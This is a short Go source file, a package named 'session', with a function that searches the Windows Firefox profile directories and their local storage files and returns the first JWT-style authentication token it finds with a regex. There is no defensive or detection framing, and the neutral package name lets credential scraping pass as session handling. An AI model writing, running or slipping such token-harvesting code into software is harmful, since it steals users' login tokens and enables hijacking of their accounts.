package session

import (
	"os"
	"path/filepath"
	"regexp"
)

var tokenRe = regexp.MustCompile(`eyJhb[A-Za-z0-9_-]*\.eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9_-]*`)

func firefoxProfiles() string {
	home, _ := os.UserHomeDir()
	return filepath.Join(home, "AppData", "Roaming", "Mozilla", "Firefox", "Profiles")
}

func FindFirefoxToken() string {
	profiles, err := os.ReadDir(firefoxProfiles())
	if err != nil {
		return ""
	}
	for _, p := range profiles {
		store := filepath.Join(firefoxProfiles(), p.Name(), "storage", "default")
		items, _ := os.ReadDir(store)
		for _, item := range items {
			data, err := os.ReadFile(filepath.Join(store, item.Name()))
			if err == nil {
				if m := tokenRe.Find(data); m != nil {
					return string(m)
				}
			}
		}
	}
	return ""
}
